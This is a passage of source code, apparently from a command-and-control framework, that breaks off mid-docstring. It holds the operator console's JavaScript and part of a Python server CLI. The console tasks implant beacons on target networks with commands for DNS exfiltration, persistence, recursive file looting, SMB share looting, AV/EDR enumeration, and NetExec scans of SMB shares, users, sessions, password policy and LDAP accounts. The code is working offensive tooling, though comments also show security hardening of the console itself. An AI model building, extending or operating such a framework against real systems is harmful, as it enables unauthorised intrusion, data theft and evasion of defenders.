  const wrap = document.getElementById("pivot-tooltip-wrap");
  if(!wrap) return;

  const wRect = wrap.getBoundingClientRect();
  const tipX = Math.max(0, Math.min(mx - wRect.left + 12, wRect.width - 280));
  const tipY = Math.max(0, Math.min(my - wRect.top - 40, wRect.height - 200));

  let html = '<div class="pivot-tooltip" style="left:'+tipX+'px;top:'+tipY+'px;position:absolute">';

  if(node.type === "c2"){
    html += '<div class="tt-header"><span class="tt-dot" style="background:#ff1a1a;box-shadow:0 0 6px #ff1a1a"></span>';
    html += '<span class="tt-title">C2 Server</span>';
    html += '<button class="tt-close" title="Close" onclick="dismissTooltip()">'+ico("close")+'</button></div>';
    html += '<div class="tt-body">';
    html += '<div class="tt-row"><span class="tt-lbl">Address</span><span class="tt-val">'+esc(window.location.host)+'</span></div>';
    html += '<div class="tt-row"><span class="tt-lbl">Protocol</span><span class="tt-val">'+esc(window.location.protocol.replace(":",""))+'</span></div>';
    html += '<div class="tt-row"><span class="tt-lbl">Role</span><span class="tt-val highlight">Team Server</span></div>';
    html += '</div>';
  } else if(node.type === "beacon"){
    html += '<div class="tt-header"><span class="tt-dot" style="background:'+node.color+';box-shadow:0 0 6px '+node.color+'"></span>';
    html += '<span class="tt-title">'+esc(node.label)+'</span>';
    html += '<button class="tt-close" title="Close" onclick="dismissTooltip()">'+ico("close")+'</button></div>';
    html += '<div class="tt-body">';
    const sub = (node.sub||"").split("\n");
    if(sub[0]) html += '<div class="tt-row"><span class="tt-lbl">Identity</span><span class="tt-val">'+esc(sub[0])+'</span></div>';
    if(sub[1]) html += '<div class="tt-row"><span class="tt-lbl">IPs</span><span class="tt-val">'+esc(sub[1])+'</span></div>';
    html += '<div class="tt-row"><span class="tt-lbl">Status</span><span class="tt-val '+(node.status==="online"?"highlight":"warn")+'">'+esc(node.status||"?")+'</span></div>';
    html += '<div class="tt-row"><span class="tt-lbl">Type</span><span class="tt-val">Implant Beacon</span></div>';
    html += '</div>';
  } else if(node.type === "host" && node.hostData){
    const d = node.hostData;
    const criticalPorts = new Set([21,23,135,139,445,3389,5900,5985]);
    const sslPorts = new Set([443,993,995,8443,636,989,990,992,5986,9443]);
    html += '<div class="tt-header"><span class="tt-dot" style="background:'+node.color+';box-shadow:0 0 6px '+node.color+'"></span>';
    html += '<span class="tt-title">'+esc(d.hostname||d.ip)+'</span>';
    html += '<button class="tt-close" title="Close" onclick="dismissTooltip()">'+ico("close")+'</button></div>';
    html += '<div class="tt-body">';
    html += '<div class="tt-row"><span class="tt-lbl">IP</span><span class="tt-val">'+esc(d.ip)+'</span></div>';
    if(d.hostname) html += '<div class="tt-row"><span class="tt-lbl">Hostname</span><span class="tt-val">'+esc(d.hostname)+'</span></div>';
    html += '<div class="tt-row"><span class="tt-lbl">MAC</span><span class="tt-val" style="font-family:var(--mono)">'+esc(d.mac||"?")+'</span></div>';
    if(d.vendor) html += '<div class="tt-row"><span class="tt-lbl">Vendor</span><span class="tt-val highlight">'+esc(d.vendor)+'</span></div>';
    if(d.os_guess) html += '<div class="tt-row"><span class="tt-lbl">OS Guess</span><span class="tt-val warn">'+esc(d.os_guess)+'</span></div>';
    if(d.type && d.type !== "?") html += '<div class="tt-row"><span class="tt-lbl">ARP Type</span><span class="tt-val">'+esc(d.type)+'</span></div>';
    if(d.ports && d.ports.length){
      html += '<div class="tt-section">Open Ports ('+d.ports.length+')</div>';
      html += '<div class="tt-ports">';
      (d.port_info||d.ports.map(String)).forEach(p => {
        const portNum = parseInt(p);
        const isCrit = criticalPorts.has(portNum);
        const isSsl = sslPorts.has(portNum);
        let cls = "tt-port";
        if(isCrit) cls += " critical";
        else if(isSsl) cls += " ssl";
        html += '<span class="'+cls+'">'+esc(String(p))+'</span>';
      });
      html += '</div>';
    }
    if(d.banners && Object.keys(d.banners).length){
      const sslBanners = [];
      const otherBanners = [];
      Object.entries(d.banners).forEach(([port, banner]) => {
        if(sslPorts.has(parseInt(port)) || banner.includes("TLS") || banner.includes("SSL") || banner.includes("CN="))
          sslBanners.push([port, banner]);
        else
          otherBanners.push([port, banner]);
      });
      if(sslBanners.length){
        html += '<div class="tt-section" style="color:#44ddaa">'+ico("lock")+' SSL/TLS Certificates</div>';
        sslBanners.forEach(([port, banner]) => {
          html += '<div class="tt-banner ssl"><strong>:'+esc(port)+'</strong> ';
          const parts = banner.split(" | ");
          parts.forEach((part, i) => {
            if(part.startsWith("CN="))
              html += '<span style="color:#44ddaa">'+esc(part)+'</span>';
            else if(part.startsWith("Issuer="))
              html += '<span style="color:var(--text2)">'+esc(part)+'</span>';
            else if(part.startsWith("Expires="))
              html += '<span style="color:var(--orange)">'+esc(part)+'</span>';
            else if(part.startsWith("SAN="))
              html += '<span style="color:#88aacc">'+esc(part)+'</span>';
            else
              html += '<span>'+esc(part)+'</span>';
            if(i < parts.length-1) html += ' <span style="color:var(--border)">|</span> ';
          });
          html += '</div>';
        });
      }
      if(otherBanners.length){
        html += '<div class="tt-section">Service Banners</div>';
        otherBanners.forEach(([port, banner]) => {
          html += '<div class="tt-banner"><strong>:'+esc(port)+'</strong> '+esc(banner)+'</div>';
        });
      }
    }
    if(!d.ports || !d.ports.length){
      html += '<div class="tt-section">Info</div>';
      html += '<div style="font-size:10px;color:var(--text2);padding:2px 0">No open ports detected. Run ARP Table or Scan Subnet.</div>';
    }
    html += '</div>';
  } else {
    html += '<div class="tt-header"><span class="tt-dot" style="background:'+node.color+'"></span>';
    html += '<span class="tt-title">'+esc(node.label)+'</span>';
    html += '<button class="tt-close" title="Close" onclick="dismissTooltip()">'+ico("close")+'</button></div>';
    html += '<div class="tt-body">';
    if(node.sub) html += '<div class="tt-row"><span class="tt-lbl">Info</span><span class="tt-val">'+esc(node.sub)+'</span></div>';
    html += '</div>';
  }
  html += '</div>';
  wrap.innerHTML = html;
}

function pivotWheel(e){
  e.preventDefault();
  const canvas = e.target;
  const rect = canvas.getBoundingClientRect();
  const mx = e.clientX - rect.left;
  const my = e.clientY - rect.top;
  const delta = e.deltaY > 0 ? 0.9 : 1.1;
  pivotApplyZoom(delta, mx, my);
}

function pivotApplyZoom(factor, cx, cy){
  const oldZ = pivotZoom;
  pivotZoom = Math.max(0.15, Math.min(5, pivotZoom * factor));
  const ratio = pivotZoom / oldZ;
  pivotPan.x = cx - (cx - pivotPan.x) * ratio;
  pivotPan.y = cy - (cy - pivotPan.y) * ratio;
  updateZoomLabel();
}

function pivotZoomIn(){
  const canvas = document.getElementById("pivot-canvas");
  if(!canvas) return;
  pivotApplyZoom(1.25, canvas.width/2, canvas.height/2);
}

function pivotZoomOut(){
  const canvas = document.getElementById("pivot-canvas");
  if(!canvas) return;
  pivotApplyZoom(0.8, canvas.width/2, canvas.height/2);
}

function pivotFitAll(){
  const canvas = document.getElementById("pivot-canvas");
  if(!canvas || !pivotNodes.length) return;
  let minX=Infinity, minY=Infinity, maxX=-Infinity, maxY=-Infinity;
  pivotNodes.forEach(n => {
    if(n.type === "subnet"){
      minX = Math.min(minX, n.x);
      minY = Math.min(minY, n.y);
      maxX = Math.max(maxX, n.x + n.w);
      maxY = Math.max(maxY, n.y + n.h);
    } else {
      const r = 40;
      minX = Math.min(minX, n.x - r);
      minY = Math.min(minY, n.y - r);
      maxX = Math.max(maxX, n.x + r);
      maxY = Math.max(maxY, n.y + r + 40);
    }
  });
  const pad = 40;
  minX -= pad; minY -= pad; maxX += pad; maxY += pad;
  const bw = maxX - minX;
  const bh = maxY - minY;
  const cw = canvas.width;
  const ch = canvas.height;
  pivotZoom = Math.min(cw / bw, ch / bh, 2);
  pivotPan.x = (cw - bw * pivotZoom) / 2 - minX * pivotZoom;
  pivotPan.y = (ch - bh * pivotZoom) / 2 - minY * pivotZoom;
  updateZoomLabel();
}

function updateZoomLabel(){
  const el = document.getElementById("pivot-zoom-label");
  if(el) el.textContent = Math.round(pivotZoom * 100) + "%";
}

async function runNetScan(){
  if(!selectedAgent) return;
  toast("info","Pivot","Network scan started...",3000);
  await api("/api/agents/"+selectedAgent+"/task",{
    method:"POST", body:JSON.stringify({cmd:"netscan", args:"", data:""})
  });
  if(panelPollTimer) clearInterval(panelPollTimer);
  panelPollTimer = setInterval(pollNetScanResult, 2000);
  pollHistory(selectedAgent);
}

async function runArpScan(){
  if(!selectedAgent) return;
  toast("info","Pivot","ARP table requested...",3000);
  await api("/api/agents/"+selectedAgent+"/task",{
    method:"POST", body:JSON.stringify({cmd:"arptable", args:"", data:""})
  });
  if(panelPollTimer) clearInterval(panelPollTimer);
  panelPollTimer = setInterval(pollArpResult, 2000);
  pollHistory(selectedAgent);
}

function showNxcMenu(btn){
  let menu = document.getElementById("nxc-menu");
  if(menu){ menu.remove(); return; }
  const scanResults = pivotScanData[selectedAgent] || [];
  const hosts = scanResults.map(h => h.ip);
  const subnet = hosts.length ? hosts[0].split(".").slice(0,3).join(".")+".0/24" : "";
  menu = document.createElement("div");
  menu.id = "nxc-menu";
  menu.className = "nxc-menu";
  let html = '<div class="nxc-title">NetExec Scans</div>';
  html += '<div class="nxc-section">Subnet Discovery</div>';
  // `subnet` is derived from `pivotScanData`, which is scan output the
  // beacon reported from the target network -- so it is a target-controlled
  // string in a JavaScript literal inside an attribute, the same shape as
  // the file browser's names. Found by the test written for those; the
  // audit's finding named the file browser and the loot list and not this.
  // One data attribute per button, bound below.
  const subnetScans = [["smb", "SMB hosts (signing, OS)"],
                       ["rdp", "RDP hosts (NLA, screenshot)"],
                       ["winrm", "WinRM hosts"],
                       ["ssh", "SSH hosts"],
                       ["mssql", "MSSQL instances"]];
  subnetScans.forEach(([proto, label]) => {
    html += '<button data-nxc-proto="'+esc(proto)+'" data-nxc-target="'
      + esc(subnet)+'">'+label+'</button>';
  });
  html += '<div class="nxc-section">Enumeration (select host)</div>';
  html += '<div class="nxc-host-pick"><select id="nxc-target">';
  if(!hosts.length) html += '<option value="">No hosts discovered</option>';
  hosts.forEach(ip => { html += '<option value="'+esc(ip)+'">'+esc(ip)+'</option>'; });
  html += '</select></div>';
  html += '<button onclick="nxcTargetRun(\'smb\',\'--shares\')">SMB Shares</button>';
  html += '<button onclick="nxcTargetRun(\'smb\',\'--users\')">SMB Users</button>';
  html += '<button onclick="nxcTargetRun(\'smb\',\'--sessions\')">SMB Sessions</button>';
  html += '<button onclick="nxcTargetRun(\'smb\',\'--pass-pol\')">Password Policy</button>';
  html += '<button onclick="nxcTargetRun(\'smb\',\'--groups\')">Domain Groups</button>';
  html += '<button onclick="nxcTargetRun(\'ldap\',\'--active-users\')">Active LDAP Users</button>';
  html += '<div class="nxc-section">AV/EDR Enum (server-side, Impacket)</div>';
  html += '<button onclick="showAvEnumDialog()">'+ico("shield")+' Remote AV/EDR Scan</button>';
  html += '<div class="nxc-section">Custom</div>';
  html += '<div class="nxc-custom"><input id="nxc-custom-args" placeholder="e.g. smb 10.0.0.0/24 --gen-relay-list /tmp/r.txt" style="width:100%"><button onclick="nxcCustomRun()">Run</button></div>';
  html += '<div class="nxc-note">Requires nxc/netexec on beacon host</div>';
  menu.innerHTML = html;
  menu.querySelectorAll("[data-nxc-proto]").forEach(el => {
    el.onclick = () => nxcRun(el.dataset.nxcProto, el.dataset.nxcTarget, "");
  });
  btn.parentElement.appendChild(menu);
  document.addEventListener("click", function closeNxc(e){
    if(!e.target.closest("#nxc-menu") && !e.target.closest("[onclick*=showNxcMenu]")){
      const m = document.getElementById("nxc-menu");
      if(m) m.remove();
      document.removeEventListener("click", closeNxc);
    }
  });
}

function nxcRun(proto, target, flags){
  if(!selectedAgent || !target) return;
  const cmd = 'nxc '+proto+' '+target+(flags?' '+flags:'');
  document.getElementById("nxc-menu")?.remove();
  toast("info","NXC","Running: "+cmd,4000);
  quickCmd('shell', cmd, 'NXC: '+proto+' scan');
}

function nxcTargetRun(proto, flags){
  const target = document.getElementById("nxc-target")?.value;
  if(!target){ toast("warn","NXC","Select a target host first",3000); return; }
  nxcRun(proto, target, flags);
}

function nxcCustomRun(){
  const args = document.getElementById("nxc-custom-args")?.value?.trim();
  if(!args){ toast("warn","NXC","Enter nxc arguments",3000); return; }
  document.getElementById("nxc-menu")?.remove();
  toast("info","NXC","Running: nxc "+args,4000);
  quickCmd('shell', 'nxc '+args, 'NXC: custom');
}

async function pollNetScanResult(){
  if(!selectedAgent) return;
  const hist = await api("/api/agents/"+selectedAgent+"/history");
  const matches = hist.filter(h => h.cmd==="netscan");
  const last = matches[matches.length-1];
  if(!last || last.status==="pending" || last.status===null) return;
  if(panelPollTimer){ clearInterval(panelPollTimer); panelPollTimer=null; }

  if(last.status==="ok" && last.output){
    const hosts = [];
    last.output.split("\n").forEach(line => {
      const m = line.match(/^\s+([\d.]+)(?:\s+\(([^)]+)\))?\s+ports:\[([^\]]*)\]/);
      if(m){
        hosts.push({
          ip: m[1],
          hostname: m[2]||"",
          ports: m[3] ? m[3].split(",").map(Number).filter(Boolean) : []
        });
      }
    });
    pivotScanData[selectedAgent] = hosts;
    toast("success","Pivot","Found "+hosts.length+" hosts",4000);
    persistScanData();
  }
  refreshPivotMap();
}

async function pollArpResult(){
  if(!selectedAgent) return;
  const hist = await api("/api/agents/"+selectedAgent+"/history");
  const matches = hist.filter(h => h.cmd==="arptable");
  const last = matches[matches.length-1];
  if(!last || last.status==="pending" || last.status===null) return;
  if(panelPollTimer){ clearInterval(panelPollTimer); panelPollTimer=null; }

  if(last.status==="ok" && last.output){
    let parsed;
    try{ parsed = JSON.parse(last.output); }catch(e){ parsed = null; }
    if(parsed && parsed.entries){
      const seen = new Set();
      const hosts = parsed.entries.filter(e => {
        if(e.self) return false;
        const o = parseInt(e.ip);
        if(o >= 224 || o === 127) return false;
        if(seen.has(e.ip)) return false;
        seen.add(e.ip);
        return true;
      }).map(e => ({
        ip: e.ip, hostname: e.hostname||"", mac: e.mac||"",
        vendor: e.vendor||"", os_guess: e.os_guess||"",
        ports: e.ports||[], port_info: e.port_info||[],
        banners: e.banners||{}, type: e.type||""
      }));
      const existing = pivotScanData[selectedAgent] || [];
      const existingIps = new Set(existing.map(h => h.ip));
      hosts.forEach(h => {
        if(existingIps.has(h.ip)){
          const old = existing.find(o => o.ip === h.ip);
          if(old) Object.assign(old, h);
        } else {
          existing.push(h);
        }
      });
      pivotScanData[selectedAgent] = existing;
      toast("success","Pivot","ARP: "+hosts.length+" devices discovered",4000);
      persistScanData();
    }
  }
  refreshPivotMap();
}

async function persistScanData(){
  if(!selectedAgent || !pivotScanData[selectedAgent]) return;
  await api("/api/agents/"+selectedAgent+"/scan",{
    method:"POST", body:JSON.stringify(pivotScanData[selectedAgent])
  });
}

async function refreshPivotMap(){
  if(!selectedAgent) return;
  const info = await api("/api/agents/"+selectedAgent);
  const allAgents = await api("/api/agents");
  buildPivotGraph(info, allAgents);
}

// ── Autocomplete ──
const AC_COMMANDS = [
  {cmd:"shell", hint:"Execute shell command", args:true},
  {cmd:"ls", hint:"List directory", args:true},
  {cmd:"lsjson", hint:"List directory (JSON with metadata)", args:true},
  {cmd:"cat", hint:"Read file", args:true},
  {cmd:"pwd", hint:"Print working directory", args:false},
  {cmd:"cd", hint:"Change directory", args:true},
  {cmd:"cp", hint:"Copy file", args:true},
  {cmd:"mv", hint:"Move/rename file", args:true},
  {cmd:"rm", hint:"Remove file/directory", args:true},
  {cmd:"mkdir", hint:"Create directory", args:true},
  {cmd:"chmod", hint:"Change permissions", args:true},
  {cmd:"write", hint:"Write text to file", args:true},
  {cmd:"upload", hint:"Upload file to agent", args:true},
  {cmd:"download", hint:"Download file from agent", args:true},
  {cmd:"exfil", hint:"Exfiltrate via DNS", args:true},
  {cmd:"sleep", hint:"Set interval + jitter", args:true},
  {cmd:"persist", hint:"Install persistence", args:true},
  {cmd:"unpersist", hint:"Remove persistence", args:true},
  {cmd:"netscan", hint:"Scan local subnet", args:true},
  {cmd:"arptable", hint:"Show ARP neighbors", args:false},
  {cmd:"proxyinfo", hint:"Show proxy configuration", args:false},
  {cmd:"avenum", hint:"Enumerate AV/EDR/SIEM tools", args:false},
  {cmd:"loot", hint:"Loot directory (recursive zip)", args:true},
  {cmd:"smbloot", hint:"SMB share browser (no impacket needed)", args:true},
  {cmd:"kill", hint:"Terminate beacon", args:false},
];

let acItems = [];
let acIdx = -1;

function getCompletions(text){
  const parts = text.split(/\s+/);
  const cmd = parts[0]||"";
  if(parts.length<=1){
    return AC_COMMANDS.filter(c => c.cmd.startsWith(cmd)).map(c => ({value:c.cmd, hint:c.hint}));
  }
  const partial = parts[parts.length-1]||"";
  const pathCmds = ["ls","cat","cd","cp","mv","rm","mkdir","chmod","download","upload","write","exfil","shell","smbloot"];
  if(!pathCmds.includes(cmd)) return [];
  const known = collectKnownPaths();
  return known.filter(p => p.startsWith(partial)||p.includes(partial))
    .slice(0,12)
    .map(p => ({value: parts.slice(0,-1).join(" ")+" "+p, hint:"path"}));
}

function collectKnownPaths(){
  const paths = new Set();
  cmdHistory.forEach(h => {
    const p = h.split(/\s+/).slice(1);
    p.forEach(a => { if(a.startsWith("/")||a.startsWith("./")) paths.add(a); });
  });
  if(typeof fbPath!=="undefined" && fbPath) paths.add(fbPath);
  return [...paths].sort();
}

function updateAutocomplete(){
  const input = document.getElementById("cmd-input");
  const dd = document.getElementById("ac-dropdown");
  const ghost = document.getElementById("ac-ghost");
  if(!input||!dd) return;
  const text = input.value;
  if(!text){ dd.classList.remove("open"); ghost.textContent=""; acItems=[]; return; }
  acItems = getCompletions(text);
  acIdx = -1;
  if(!acItems.length){ dd.classList.remove("open"); ghost.textContent=""; return; }
  ghost.textContent = acItems[0].value;
  dd.innerHTML = "";
  acItems.forEach((item,i) => {
    const el = document.createElement("div");
    el.className = "ac-item";
    el.innerHTML = esc(item.value)+'<span class="hint">'+esc(item.hint)+'</span>';
    el.onmousedown = e => { e.preventDefault(); input.value=item.value; dd.classList.remove("open"); ghost.textContent=""; input.focus(); };
    dd.appendChild(el);
  });
  dd.classList.add("open");
}

function handleInputKey(e){
  const input = document.getElementById("cmd-input");
  const dd = document.getElementById("ac-dropdown");
  const ghost = document.getElementById("ac-ghost");

  if(e.key==="Tab"){
    e.preventDefault();
    if(acItems.length>0){
      const pick = acIdx>=0 ? acItems[acIdx] : acItems[0];
      input.value = pick.value;
      dd.classList.remove("open");
      ghost.textContent = "";
      acItems = [];
    }
    return;
  }
  if(e.key==="Enter"){
    dd.classList.remove("open");
    ghost.textContent = "";
    sendCmd();
    e.preventDefault();
    return;
  }
  if(e.key==="Escape"){
    dd.classList.remove("open");
    ghost.textContent = "";
    acItems = [];
    return;
  }
  if(dd.classList.contains("open")){
    if(e.key==="ArrowDown"){
      e.preventDefault();
      acIdx = Math.min(acIdx+1, acItems.length-1);
      highlightAcItem();
      return;
    }
    if(e.key==="ArrowUp" && acIdx>=0){
      e.preventDefault();
      acIdx--;
      highlightAcItem();
      return;
    }
  }
  if(e.key==="ArrowUp"){
    e.preventDefault();
    if(cmdIdx<cmdHistory.length-1){cmdIdx++;input.value=cmdHistory[cmdHistory.length-1-cmdIdx]||""}
  } else if(e.key==="ArrowDown"){
    e.preventDefault();
    if(cmdIdx>0){cmdIdx--;input.value=cmdHistory[cmdHistory.length-1-cmdIdx]||""}
    else{cmdIdx=-1;input.value=""}
  }
}

function highlightAcItem(){
  const dd = document.getElementById("ac-dropdown");
  const ghost = document.getElementById("ac-ghost");
  if(!dd) return;
  [...dd.children].forEach((el,i) => el.classList.toggle("selected", i===acIdx));
  if(acIdx>=0 && acItems[acIdx]) ghost.textContent = acItems[acIdx].value;
}

// ── Settings panel ──
let settingsOpen = false;

function toggleSettings(){
  const panel = document.getElementById("settings-panel");
  if(!panel) return;
  settingsOpen = !settingsOpen;
  panel.classList.toggle("open", settingsOpen);
  if(settingsOpen) loadSettings();
}

document.addEventListener("click", e => {
  const panel = document.getElementById("settings-panel");
  const wrap = e.target.closest(".gear-wrap");
  if(panel && panel.classList.contains("open") && !wrap){
    panel.classList.remove("open");
    settingsOpen = false;
  }
});

async function loadSettings(){
  const body = document.getElementById("settings-body");
  if(!body) return;
  try{
    const cfg = await api("/api/server/config");
    const proto = cfg.ssl ? "https" : "http";
    const listen = proto+"://"+cfg.host+":"+cfg.port;
    const keyStatus = '<span class="cfg-value ok">'+esc(cfg.key_type)+'</span>';
    const sslStatus = cfg.ssl
      ? '<span class="cfg-value secure">'+ico("lock")+' Enabled'+(cfg.cert?' ('+esc(cfg.cert)+')':' (self-signed)')+'</span>'
      : '<span class="cfg-value warn">'+ico("unlock")+' Disabled</span>';
    const keyPreview = cfg.enc_key.length > 20 ? cfg.enc_key.substring(0,20)+"..." : cfg.enc_key;

    body.innerHTML = `
      <div class="cfg-section">
        <div class="cfg-section-title">${ico('globe')} Network</div>
        <div class="cfg-row"><span class="cfg-label">Beacons</span><span class="cfg-value">${esc(listen)}</span></div>
        <div class="cfg-row"><span class="cfg-label">SSL/TLS</span>${sslStatus}</div>
        <div class="cfg-row"><span class="cfg-label">GUI</span><span class="cfg-value">${esc(proto+"://"+(cfg.operator_host==="0.0.0.0"?"localhost":cfg.operator_host)+":"+cfg.operator_port)}</span></div>
      </div>
      <div class="cfg-section">
        <div class="cfg-section-title">${ico('lock')} Security</div>
        <div class="cfg-row">
          <span class="cfg-label">Encryption</span>${keyStatus}
        </div>
        <div class="cfg-row">
          <span class="cfg-label">Enc Key</span>
          <span class="cfg-value" id="cfg-enc-key" style="cursor:pointer" title="Click to reveal">${esc(keyPreview)}</span>
          <button class="cfg-copy" onclick="copyToClipboard('${esc(cfg.enc_key)}','Encryption key')">copy</button>
        </div>
        <div class="cfg-row">
          <span class="cfg-label">Token</span>
          <span class="cfg-value" style="cursor:pointer" onclick="this.textContent=this.dataset.full||this.textContent" data-full="${esc(cfg.operator_token)}">${esc(cfg.operator_token.substring(0,12)+"...")}</span>
          <button class="cfg-copy" onclick="copyToClipboard('${esc(cfg.operator_token)}','Operator token')">copy</button>
        </div>
      </div>
      <div class="cfg-section">
        <div class="cfg-section-title">${ico('folder')} Storage</div>
        <div class="cfg-row"><span class="cfg-label">Data Dir</span><span class="cfg-value">${esc(cfg.data_dir)}</span></div>
      </div>
      <div class="cfg-section">
        <div class="cfg-section-title">${ico('chart')} Statistics</div>
        <div class="cfg-row"><span class="cfg-label">Uptime</span><span class="cfg-uptime">${formatUptime(cfg.uptime)}</span></div>
        <div class="cfg-stats-row">
          <div class="cfg-stat"><span class="num" style="color:var(--green)">${cfg.agents_online}</span> online</div>
          <div class="cfg-stat"><span class="num" style="color:var(--text)">${cfg.agents_total}</span> total</div>
          <div class="cfg-stat"><span class="num" style="color:var(--yellow)">${cfg.tasks_total}</span> tasks</div>
        </div>
      </div>
    `;

    const encKeyEl = document.getElementById("cfg-enc-key");
    if(encKeyEl){
      encKeyEl.onclick = () => { encKeyEl.textContent = cfg.enc_key; };
    }
  }catch(e){
    body.innerHTML = '<div style="padding:20px;color:#ff6666">Failed to load config</div>';
  }
}

function copyToClipboard(text, label){
  navigator.clipboard.writeText(text).then(() => {
    toast("info","Copied",esc(label)+" copied to clipboard",2000);
  }).catch(() => {
    const ta = document.createElement("textarea");
    ta.value = text;
    document.body.appendChild(ta);
    ta.select();
    document.execCommand("copy");
    document.body.removeChild(ta);
    toast("info","Copied",esc(label)+" copied to clipboard",2000);
  });
}

// A rescue no beacon can claim is told once, not every tick: the server
// keeps the last 50 and never clears them, so each is keyed on who sent it
// and when. Several found in one poll -- a console opened on a server that
// has been up for a week, or a burst -- are one notification that counts
// them; the Server Log has each.
let seenRescues = {};
async function refreshRescues(){
  if(!storedToken()) return;
  const r = await api("/api/rescues/unattributed");
  // Served newest first; announced oldest first, so the newest ends on top.
  const fresh = (r.unattributed || []).slice().reverse().filter(rec => {
    const key = rec.fingerprint+"@"+rec.at;
    if(seenRescues[key]) return false;
    seenRescues[key] = true;
    return true;
  });
  if(fresh.length > 1){
    toast("warning", fresh.length+" Unknown Beacons Are Stuck",
      fresh.length+" stuck beacons match no agent<br>Each is in the Server Log", 10000);
  } else if(fresh.length === 1){
    const rec = fresh[0];
    const fp = ("0000"+(rec.fingerprint|0).toString(16)).slice(-4);
    toast("warning", "Unknown Beacon Is Stuck",
      "fingerprint "+esc(fp)+" matches no agent<br>"+esc(rec.summary), 10000);
  }
}

// The block below has its shape pinned by
// `test_the_page_prompts_when_no_token_is_stored` in
// `software/tests/test_c2_hardening.py`: its regex requires the agent
// refresh timer as the first line of the branch and allows at most 400
// characters between that and the `else`. This branch has taken it to 323,
// and a comment inside the block counts -- which is why this one is out
// here, and why it does not quote that line either: two tests find it by
// searching for its text, and one of them counts the hits. A line added in
// there that overruns the bound fails a test in a file nobody would think
// to open from this one, so raise the bound there in the same commit, or
// put the work in a function and call it from here.
//
// `refreshTunnel()` is in there beside `refreshListeners()` for the same
// reason that one is: both draw a header pill, and whether the tunnel
// server is up is a thing to see on arrival rather than at the first
// tick of the poll two seconds later.
if(storedToken()){
  setInterval(refreshAgents, 3000);
  setInterval(refreshRescues, 3000);
  refreshListeners();
  refreshTunnel();
  startListenerPoll();
  setInterval(checkTaskResults, 2500);
  refreshAgents();
  refreshRescues();
  // A shell the operator had open before a reload goes back on screen.
  opshellResume();
  toast("info","Server Online","Listening for beacon connections<br>Beacon traffic accepted on any POST path",6000);
} else {
  askForToken(false);
}
</script>
<script src="/static/agent.js" defer></script>
</body>
</html>
"""


# ── CLI ──

# Where the operator token is kept so the operator can read it without it
# ever being on a command line or in a log: <data dir>/operator-token, 0600.
_TOKEN_FILE = "operator-token"


def _from_environment(name: str) -> Optional[str]:
    """The variable's value, or None when it is unset or blank.

    Removed from the environment as it is read, so the nxc, impacket and
    other tools this server starts do not inherit the secret.
    """
    value = os.environ.pop(name, None)
    return value.strip() if value and value.strip() else None


def _write_operator_token(data_dir: Path, token: str) -> Path:
    """Keep `token` in <data_dir>/operator-token, readable by its owner only.

    Created at 0600 rather than created and then chmod-ed, so it is never
    readable by anyone else, not even briefly. A file from an earlier run is
    removed first, because open() applies the mode only to a file it creates
    and would leave an older, looser one as it was; O_EXCL then also refuses
    a link planted in its place. Raises OSError naming the path, never the
    token.
    """
    path = data_dir / _TOKEN_FILE
    try:
        os.unlink(path)
    except FileNotFoundError:
        pass
    flags = os.O_WRONLY | os.O_CREAT | os.O_EXCL | getattr(os, "O_NOFOLLOW", 0)
    fd = os.open(path, flags, 0o600)
    with os.fdopen(fd, "w", encoding="utf-8") as handle:
        handle.write(token + "\n")
    return path


def _build_supervisor(args, parser, data_dir=None):
    """A Supervisor for the listeners in `--config` and the store, or None.

    Imported here rather than at the top of the file on purpose. The
    supervisor pulls in the three listener classes, and keeping the DNS
    parser, the QUIC reassembler and the hand-written SMB2 parser out of
    this process is the reason listeners are separate processes at all --
    so they are loaded only by a deployment that actually asked to manage
    some. See listeners/errors.py.

    A config that cannot be read is fatal rather than a warning. The
    symptom of a listener that was silently not configured is a beacon
    that never checks in, which is the hardest failure in this project to
    attribute.
    """
    stored = load_stored_listeners(data_dir) if data_dir is not None else []
    if not args.config and not stored:
        return None

    import yaml

    from software.c2.listeners.supervisor import Supervisor

    config = {}
    if args.config:
        try:
            with open(args.config) as handle:
                config = yaml.safe_load(handle) or {}
        except (OSError, yaml.YAMLError) as exc:
            parser.error("could not read %s: %s" % (args.config, exc))
    try:
        specs = specs_from(config, stored)
    except ValueError as exc:
        parser.error("%s: %s" % (args.config or LISTENER_STORE_FILE, exc))
    if not specs:
        return None

    token = os.environ.get("RACCOON_LISTENER_TOKEN")
    refusal = refuse_dns_without_token(specs, token)
    if refusal:
        parser.error("%s configures a DNS listener, and %s"
                     % (args.config or LISTENER_STORE_FILE, refusal))
    return Supervisor(specs, managed=not args.no_manage_listeners,
                      listener_token=token,
                      server_header=server_banner())


def _build_tunnel_supervisor(args, parser, data_dir=None):
    """A TunnelSupervisor for the YAML block or the console's, or None.

    Imported here rather than at the top of the file for the reason
    `_build_supervisor` is: a deployment that configures no tunnel server
    should not load the module that spawns one. This import is cheaper
    than the listeners' -- the supervisor spawns a child and holds no
    protocol code at all -- but the rule is the same one.

    A block that cannot be run is fatal with the field named, rather than
    a warning. A tunnel server that was silently not configured shows up
    as an endpoint that never appears, and so do a wrong PSK, a blocked
    egress and a proxy that refuses CONNECT; an operator chasing it has
    no way to tell those apart.
    """
    stored = load_stored_tunnel(data_dir) if data_dir is not None else {}
    if not args.config and not stored:
        return None

    import yaml

    from software.c2.tunnel.supervisor import TunnelSupervisor

    config = {}
    if args.config:
        try:
            with open(args.config) as handle:
                config = yaml.safe_load(handle) or {}
        except (OSError, yaml.YAMLError) as exc:
            parser.error("could not read %s: %s" % (args.config, exc))
    try:
        block = tunnel_block_from(config, stored)
    except ValueError as exc:
        parser.error("%s: %s" % (args.config or TUNNEL_STORE_FILE, exc))
    if block is None:
        return None
    return TunnelSupervisor(block, Path(args.data_dir),
                            managed=not args.no_manage_listeners)


def _build_carrier_supervisor(args, parser):
    """A CarrierSupervisor for `c2.gsocket_carrier` in `--config`, or None.

    Imported here rather than at the top of the file for the reason
    `_build_supervisor` is, though less of it applies: `config`,
    `secrets` and `supervisor` are deferred to a deployment that
    actually configures a carrier, while `carrier.py` itself is already
    loaded at module scope -- the import at the top of this file takes
    `CarrierError` from it, so that a refusal can be turned into a
    status code. That is cheap and deliberate: the module is standard
    library plus `gsocket/config.py`, with none of the protocol code the
    listeners' split exists to keep out of this process.

    A block that cannot be run is fatal with the offending value named,
    rather than a warning. This is also the only place anything calls
    `load_carriers` on a real configuration file, which is what makes its
    strictness a property of the running system: a `c2.gsocket_carrier`
    entry holding a key nobody reads -- `local_port`, say, which is real
    on the implant's side of the same feature and has no reader on this
    one -- would otherwise look applied. And the symptom of a carrier
    that was silently not configured is a beacon that never checks in,
